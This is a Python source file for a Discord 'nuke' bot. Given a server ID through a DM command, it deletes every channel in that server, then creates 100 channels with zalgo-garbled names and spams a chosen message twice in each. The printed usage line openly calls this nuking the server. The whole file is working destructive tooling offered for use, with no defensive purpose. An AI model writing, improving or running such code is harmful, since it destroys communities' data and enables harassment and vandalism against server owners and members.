import discord
import random
import asyncio
from discord.ext import commands

# Note: Requires discord.py [voice] or [speed] for better performance
# Requires Intents.guilds and Intents.messages to function

TOKEN = input("Enter bot token: ")
print("How to use: in bot DMs, type ?sp/1 then the server ID to nuke.")

intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.message_content = True

bot = commands.Bot(command_prefix='?', intents=intents)

def generate_zalgo_name(index):
    # Generates a string with randomized zalgo-style characters
    zalgo_chars = [u'\u030d', u'\u030e', u'\u0304', u'\u0305', u'\u033f', u'\u0311', u'\u0306', u'\u0310', u'\u0352', u'\u0357', u'\u0351', u'\u0307', u'\u0308', u'\u030a', u'\u0342', u'\u0343', u'\u0344', u'\u034a', u'\u034b', u'\u034c', u'\u0303', u'\u0302', u'\u030c', u'\u0350', u'\u0300', u'\u0301', u'\u030b', u'\u030f', u'\u0312', u'\u0313', u'\u0314', u'\u033d', u'\u0309', u'\u0363', u'\u0364', u'\u0365', u'\u0366', u'\u0367', u'\u0368', u'\u0369', u'\u036a', u'\u036b', u'\u036c', u'\u036d', u'\u036e', u'\u036f', u'\u033e', u'\u035b', u'\u0346', u'\u031a']
    base = f"channel-{index}-"
    zalgo_suffix = "".join(random.choice(zalgo_chars) for _ in range(10))
    return base + zalgo_suffix

async def process_channel(guild, name, message_content):
    try:
        new_channel = await guild.create_text_channel(name)
        # Send the message twice as requested
        await new_channel.send(message_content)
        await new_channel.send(message_content)
    except discord.Forbidden:
        pass
    except discord.HTTPException:
        await asyncio.sleep(1) # Basic rate limit backing

@bot.command(name='sp/1')
async def setup_server(ctx, guild_id: int, *, content: str):
    # Ensure this only runs via DM
    if not isinstance(ctx.channel, discord.DMChannel):
        return

    guild = bot.get_guild(guild_id)
    if not guild:
        await ctx.send("Guild not found or bot not in guild.")
        return

    # 1. Delete all existing channels
    delete_tasks = [channel.delete() for channel in guild.channels]
    await asyncio.gather(*delete_tasks, return_exceptions=True)

    # 2. Create 100 new channels and spam
    # Use chunks to avoid hitting global rate limits too hard
    for i in range(1, 101):
        name = generate_zalgo_name(i)
        asyncio.create_task(process_channel(guild, name, content))
        
        # Minor delay every 5 channels to respect API health
        if i % 5 == 0:
            await asyncio.sleep(0.5)

@bot.event
async def on_ready():
    print(f'Logged in as {bot.user.name}')

bot.run(TOKEN)
